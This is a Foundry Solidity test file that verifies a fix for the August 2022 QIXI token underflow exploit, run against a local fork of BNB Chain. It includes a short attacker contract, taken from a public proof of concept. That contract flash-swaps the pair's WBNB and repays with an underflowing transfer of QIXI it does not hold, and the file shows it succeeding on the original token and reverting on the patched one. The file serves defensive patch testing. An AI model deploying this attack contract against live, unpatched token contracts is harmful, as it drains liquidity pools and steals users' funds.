// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the QIXI (Aug 2022) underflow.
//
// The fix (patch/fix.diff): QIXI's `_basicTransfer`, used by the 0.01% fee scatter in
// `_transfer`, debits/credits with the contract's own SafeMath `sub`/`add` instead of raw
// `-=`/`+=`. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/Token.sol) compiled with the on-chain contract's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-08-Qixi_exp --match-path test/Qixi_patch.sol -vv

interface IQixiToken {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

IQixiToken constant WBNB_ = IQixiToken(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IQixiToken constant QIXI_ = IQixiToken(0x65F11B2de17c4af7A8f70858D6CcB63AAC215697);
IPairLike constant PAIR_ = IPairLike(0x88fF4f62A75733C0f5afe58672121568a680DE84);

/// The DeFiHackLabs attack from test/Qixi_exp.sol (testExploit + pancakeCall), moved into its
/// own contract so it can run against both versions. Starts with 0 QIXI, like the PoC.
contract QixiAttacker {
    function run() external {
        PAIR_.swap(0, WBNB_.balanceOf(address(PAIR_)) - 1e7, address(this), bytes("0x123"));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        QIXI_.transfer(address(PAIR_), 999_999_999_999_999e18);
    }
}

contract QixiPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x65f11b2de17c4af7a8f70858d6ccb63aac215697.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 20_120_884);
        vm.label(address(QIXI_), "QIXI");
        vm.label(address(PAIR_), "QIXI/WBNB pair");
        vm.label(address(WBNB_), "WBNB");
    }

    function _applyPatch() internal {
        vm.etch(address(QIXI_), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original token the zero-balance attacker drains the pair's WBNB.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWbnbBefore = WBNB_.balanceOf(address(PAIR_));
        QixiAttacker attacker = new QixiAttacker();
        assertEq(QIXI_.balanceOf(address(attacker)), 0, "attacker starts with no QIXI");
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker WBNB", WBNB_.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB_.balanceOf(address(PAIR_)), 18);
        emit log_named_uint("vulnerable: attacker QIXI after (underflowed)", QIXI_.balanceOf(address(attacker)));
        assertEq(WBNB_.balanceOf(address(attacker)), pairWbnbBefore - 1e7, "pair drained to 1e7 wei");
        assertGt(QIXI_.balanceOf(address(attacker)), type(uint256).max / 2, "balance wrapped to ~2^256");
    }

    /// The patched token: the same attack reverts and the pair keeps all its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB_.balanceOf(address(PAIR_));
        uint256 pairQixiBefore = QIXI_.balanceOf(address(PAIR_));
        QixiAttacker attacker = new QixiAttacker();

        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB_.balanceOf(address(PAIR_)), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB_.balanceOf(address(attacker)), 18);
        assertEq(WBNB_.balanceOf(address(PAIR_)), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(QIXI_.balanceOf(address(PAIR_)), pairQixiBefore, "pair QIXI unchanged");
        assertEq(WBNB_.balanceOf(address(attacker)), 0, "attacker gets no WBNB");
        assertEq(QIXI_.balanceOf(address(attacker)), 0, "attacker balance did not wrap");
    }

    /// A holder's normal transfer still works on the patched token, with the same fee
    /// scatter and 2% burn as before; a sender without QIXI is refused.
    function test_patched_holderTransferStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(QIXI_), alice, 100e18);

        uint256 supplyBefore = QIXI_.totalSupply();
        vm.prank(alice);
        assertTrue(QIXI_.transfer(bob, 10e18));

        uint256 freeToken = 10e18 / 10000; // scattered to 10 addresses
        uint256 net = 10e18 - freeToken;
        assertEq(QIXI_.balanceOf(alice), 90e18, "alice debited exactly the amount sent");
        assertEq(QIXI_.balanceOf(bob), net - (net * 2) / 100, "bob gets amount - scatter - 2% burn");
        assertEq(QIXI_.totalSupply(), supplyBefore, "no supply created");

        vm.prank(bob);
        vm.expectRevert(bytes(""));
        QIXI_.transfer(alice, 10e18); // more than bob holds: refused instead of wrapping

        address carol = makeAddr("carol");
        vm.prank(carol);
        vm.expectRevert(bytes(""));
        QIXI_.transfer(bob, 1e18); // zero balance: refused
    }

    /// An honest QIXI -> WBNB swap through the pair still works on the patched token.
    function test_patched_honestSwapStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(QIXI_), alice, 100e18);

        (uint112 r0, uint112 r1,) = PAIR_.getReserves();
        vm.prank(alice);
        QIXI_.transfer(address(PAIR_), 100e18);
        uint256 amountIn = QIXI_.balanceOf(address(PAIR_)) - r0; // net of the token's fees
        uint256 amountInWithFee = amountIn * 9975;
        uint256 out = (amountInWithFee * r1) / (uint256(r0) * 10000 + amountInWithFee);

        PAIR_.swap(0, out, alice, "");
        emit log_named_decimal_uint("patched: QIXI in (net of fees)", amountIn, 18);
        emit log_named_decimal_uint("patched: WBNB out", out, 18);
        assertGt(out, 0);
        assertEq(WBNB_.balanceOf(alice), out, "alice receives the quoted WBNB");
        assertLt(out, uint256(r1) / 2, "a fair-sized trade, not a drain");
    }
}
